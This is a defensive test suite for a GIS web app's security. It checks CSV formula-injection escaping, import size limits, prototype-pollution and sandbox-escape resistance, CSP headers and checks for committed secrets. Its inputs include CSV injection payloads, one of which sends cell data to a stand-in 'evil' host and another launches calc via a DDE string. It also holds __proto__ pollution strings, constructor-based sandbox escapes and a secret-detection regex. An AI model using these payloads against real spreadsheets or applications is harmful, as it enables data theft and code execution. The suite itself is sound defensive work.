import { describe, expect, it } from 'vitest';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { csvCell, neutralizeFormula } from '../export/csv';
import { generateExportContent } from '../export/generate';
import { MAX_IMPORT_BYTES, assertImportSize, fileService } from '../../services/fileService';
import { compileExpression } from '../expressions/safeEvaluator';
import type { ExportOptions, GeoFeature } from '../../types/gis';

const root = process.cwd();
const read = (f: string) => readFileSync(join(root, f), 'utf8');

describe('CSV export · formula injection (CWE-1236)', () => {
  it.each([
    ['=HYPERLINK("https://evil/?"&A2,"x")', true],
    ["=cmd|' /C calc'!A0", true],
    ['@SUM(1+1)', true],
    ["+cmd|' /C calc'!A0", true],
    ["-2+3+cmd|' /C calc'!A0", true],
    ['\t=1+1', true],
    ['\r=1+1', true],
  ])('neutralizes %j', (input, dangerous) => {
    const out = neutralizeFormula(input);
    expect(out.startsWith("'")).toBe(dangerous);
    expect(out.slice(1)).toBe(input);
  });

  it.each(['-3.5', '+34 600 123 456', '-1', '(+34) 91 123 45 67', 'Madrid', 'a=b', '', '12', '1e5'])('leaves %j untouched', (input) => {
    expect(neutralizeFormula(input)).toBe(input);
  });

  it('numbers, booleans, null and quoting still work', () => {
    expect(csvCell(-5)).toBe('-5');
    expect(csvCell(true)).toBe('true');
    expect(csvCell(null)).toBe('');
    expect(csvCell('a,b')).toBe('"a,b"');
    expect(csvCell('di "x"')).toBe('"di ""x"""');
    expect(csvCell('=1+1,2')).toBe('"\'=1+1,2"');
  });

  it('the exported CSV has no cell, header included, that a spreadsheet would run as a formula', () => {
    const features: GeoFeature[] = [
      {
        type: 'Feature',
        properties: { name: '=HYPERLINK("https://evil","click")', '@total': '@SUM(A1)', phone: '+34 600 123 456', delta: -4.2 },
        geometry: { type: 'Point', coordinates: [-3.7, 40.4] },
      },
    ];
    const options: ExportOptions = {
      format: 'csv',
      scope: 'active',
      crs: 'EPSG:4326',
      precision: 6,
      selectedProperties: ['name', '@total', 'phone', 'delta'],
      fileName: 'x',
      minify: false,
    };
    const { content } = generateExportContent(features, options);
    const [header, row] = content.replace('\uFEFF', '').split('\n');
    expect(header.split(',')[1]).toBe("'@total");
    expect(row).toContain(`"'=HYPERLINK(""https://evil"",""click"")"`);
    expect(row).toContain('+34 600 123 456');
    expect(row).toContain('-4.2');
    expect(row).not.toMatch(/(^|,)"?[=@]/);
  });
});

describe('Import · size limit', () => {
  it('refuses a file over the limit before reading it, with a message that names it', () => {
    const big = { name: 'enorme.geojson', size: MAX_IMPORT_BYTES + 1 };
    expect(() => assertImportSize(big)).toThrow(/enorme\.geojson/);
    expect(() => assertImportSize({ name: 'ok.geojson', size: MAX_IMPORT_BYTES })).not.toThrow();
  });

  it('every importer applies it', async () => {
    const huge = { name: 'x', size: MAX_IMPORT_BYTES + 1, text: () => Promise.reject(new Error('must not be read')) } as unknown as File;
    await expect(fileService.parseGeoJsonFiles([huge])).rejects.toThrow(/límite|limit/i);
    await expect(fileService.parseCsvFiles([huge])).rejects.toThrow(/límite|limit/i);
    await expect(fileService.parseXmlGeoFiles([huge])).rejects.toThrow(/límite|limit/i);
  });
});

describe('Hostile property names', () => {
  it('a GeoJSON with __proto__ / constructor properties does not touch Object.prototype', async () => {
    const text =
      '{"type":"FeatureCollection","features":[{"type":"Feature","properties":{"__proto__":{"polluted":"yes"},"constructor":{"prototype":{"polluted":"yes"}},"name":"x"},"geometry":{"type":"Point","coordinates":[0,0]}}]}';
    const file = new File([text], 'p.geojson', { type: 'application/geo+json' });
    await fileService.parseGeoJsonFiles([file]);
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
  });

  it('CSV headers named __proto__ / constructor do not pollute either', async () => {
    const csv = '__proto__,constructor,lon,lat\n1,2,-3.7,40.4\n';
    const layers = await fileService.parseCsvFiles([new File([csv], 'p.csv', { type: 'text/csv' })]);
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    expect(layers[0].features).toHaveLength(1);
  });

  it('the expression language cannot reach the prototype chain or the global scope', () => {
    const f: GeoFeature = { type: 'Feature', properties: { a: 1 }, geometry: null as never };
    for (const expr of [
      'properties.constructor',
      'properties.__proto__',
      'feature.constructor.constructor("return 1")()',
      'Math.constructor',
      'globalThis',
      'window',
      '"x".constructor',
    ]) {
      let result: unknown;
      try {
        result = compileExpression(expr)(f, 0);
      } catch {
        result = 'blocked';
      }
      expect(['blocked', null], expr).toContain(result);
    }
  });
});

describe('Deployment headers (public/_headers)', () => {
  const headers = read('public/_headers');
  // The full policy may be enforced (Content-Security-Policy) or in trial mode (…-Report-Only): both are checked.
  const policies = [...headers.matchAll(/^\s+(Content-Security-Policy(?:-Report-Only)?): (.+)$/gm)].map((m) => ({
    enforced: m[1] === 'Content-Security-Policy',
    value: m[2],
  }));
  const csp = policies.find((p) => p.value.includes('default-src'))?.value ?? '';
  it('has the full policy, with the directives that cannot break the app', () => {
    expect(csp).toContain("default-src 'self'");
    for (const d of ["object-src 'none'", "base-uri 'self'", "form-action 'self'", "frame-ancestors 'self'"]) expect(csp).toContain(d);
  });

  it('the full policy forbids inline and eval scripts and plugin content', () => {
    const script = csp.match(/script-src ([^;]+)/)![1];
    expect(script).not.toMatch(/unsafe-inline|unsafe-eval|\*/);
    expect(csp).toContain("object-src 'none'");
    expect(csp).toContain("default-src 'self'");
  });

  it('lists every external host the source code talks to, so enabling it will not break maps or analytics', () => {
    const sources = [read('src/core/basemaps.ts'), read('index.html')].join('\n');
    const hosts = new Set([...sources.matchAll(/https:\/\/([a-z0-9.-]+\.[a-z]{2,})(?=[/'"`$?])/gi)].map((m) => m[1].toLowerCase()));
    const tileOrApiHosts = [...hosts].filter((h) => /^(tile\.|tiles\.|maps\.geoapify\.com$)|workers\.dev$/.test(h));
    expect(tileOrApiHosts.length).toBeGreaterThanOrEqual(4); // OSM, Geoapify, OpenFreeMap, tracker; attribution links are not requests;
    for (const h of tileOrApiHosts) expect(csp, h).toContain(`https://${h}`);
    for (const h of ['fonts.googleapis.com', 'fonts.gstatic.com']) expect(csp).toContain(h);
  });

  it('index.html has no inline event handlers or inline scripts that the strict policy would block', () => {
    const html = read('index.html');
    expect(html).not.toMatch(/\son[a-z]+="/i);
    const inlineScripts = [...html.matchAll(/<script(?![^>]*\bsrc=)([^>]*)>/g)].map((m) => m[1]);
    for (const attrs of inlineScripts) expect(attrs).toContain('application/ld+json'); // data blocks are not executed
  });

  it('has transport and framing protection', () => {
    expect(headers).toMatch(/Strict-Transport-Security: max-age=\d{7,}/);
    expect(headers).toContain('X-Content-Type-Options: nosniff');
    expect(headers).toContain('Cross-Origin-Opener-Policy: same-origin');
  });
});

describe('Repository hygiene', () => {
  it('the CI token is read-only', () => {
    expect(read('.github/workflows/ci.yml')).toMatch(/^permissions:\s*\n\s+contents: read/m);
  });

  it('no secret-looking value is committed (the only public key is the analytics one, which is public by design)', () => {
    const files = ['index.html', 'vite.config.ts', '.env.example', 'src/core/basemaps.ts'].map(read).join('\n');
    expect(files).not.toMatch(/AIza[0-9A-Za-z_-]{30,}|sk-[A-Za-z0-9]{20,}|ghp_[A-Za-z0-9]{30,}|-----BEGIN [A-Z ]*PRIVATE KEY-----/);
    expect(read('.env.example')).toMatch(/^VITE_GEOAPIFY_API_KEY=\s*$/m);
  });

  it('publishes a security contact that has not expired', () => {
    const txt = read('public/.well-known/security.txt');
    expect(txt).toMatch(/^Contact: https:\/\//m);
    expect(new Date(txt.match(/^Expires: (.+)$/m)![1]).getTime()).toBeGreaterThan(Date.now());
  });
});
